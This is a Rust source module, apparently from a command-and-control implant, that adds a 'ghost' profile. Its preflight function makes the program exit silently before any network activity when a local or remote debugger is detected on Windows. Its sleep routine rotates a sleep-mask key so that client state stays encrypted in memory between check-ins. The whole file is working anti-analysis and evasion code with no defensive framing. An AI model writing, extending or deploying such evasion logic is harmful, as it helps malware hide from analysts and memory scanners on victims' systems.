//! Ghost build profile hooks: preflight debugger gate (Windows) and
//! slice-based idle sleep with sleep-mask key rotation every >=5s.

use std::time::Duration;

use tokio::sync::Notify;

use crate::runtime::TaskRuntime;
use crate::sleepmask::SleepGuard;
use crate::stealth::zeroize;

/// Ghost environment gate: in the ghost profile on Windows, exit silently
/// before any network activity when a debugger is attached. No-op otherwise.
pub fn preflight() -> Result<(), String> {
    #[cfg(all(feature = "ghost", windows))]
    {
        #[link(name = "kernel32")]
        extern "system" {
            fn IsDebuggerPresent() -> i32;
            fn CheckRemoteDebuggerPresent(process: *mut std::ffi::c_void, present: *mut i32) -> i32;
            fn GetCurrentProcess() -> *mut std::ffi::c_void;
        }
        unsafe {
            if IsDebuggerPresent() != 0 {
                return Err("ghost gate: local debugger present".into());
            }
            let mut present: i32 = 0;
            if CheckRemoteDebuggerPresent(GetCurrentProcess(), &mut present) != 0 && present != 0 {
                return Err("ghost gate: remote debugger present".into());
            }
        }
        Ok(())
    }
    #[cfg(not(all(feature = "ghost", windows)))]
    {
        Ok(())
    }
}

fn ghost_scrub() {
    let mut scratch = [0u8; 256];
    for (i, b) in scratch.iter_mut().enumerate() {
        *b = (i as u8) ^ (((i as u8).wrapping_mul(31)).wrapping_add(7));
    }
    zeroize(&mut scratch);
}

/// Sleeps for `duration` or until the task runtime wakes us. In the ghost
/// profile the interval is split into 4 slices, the scratch buffer is scrubbed
/// each slice, and for sleeps >= 5s the sleep-mask guard is rotated at slice
/// boundaries while client state stays masked. Returns false only when the
/// caller should stop (never for the async runtime used here).
pub async fn sleep_with_guard(
    duration: Duration,
    notify: &Notify,
    mut guard: Option<&mut SleepGuard>,
    rt: &mut TaskRuntime,
) -> bool {
    if duration.is_zero() {
        return true;
    }
    #[cfg(feature = "ghost")]
    {
        let steps: u32 = if duration < Duration::from_millis(4) { 1 } else { 4 };
        let step = duration / steps;
        let rotate = guard.is_some() && duration >= Duration::from_secs(5) && steps > 1;
        for i in 0..steps {
            let wait = if i == steps - 1 {
                duration - step * (steps - 1)
            } else {
                step
            };
            tokio::select! {
                _ = tokio::time::sleep(wait) => {}
                _ = notify.notified() => { return true; }
            }
            ghost_scrub();
            if rotate && i < steps - 1 {
                if let Some(g) = guard.as_mut() {
                    if let Err(e) = g.rotate(rt) {
                        eprintln!("sleep mask rotate failed: {e}");
                    }
                }
            }
        }
        true
    }
    #[cfg(not(feature = "ghost"))]
    {
        let _ = (&mut guard, rt);
        tokio::select! {
            _ = tokio::time::sleep(duration) => {}
            _ = notify.notified() => {}
        }
        true
    }
}
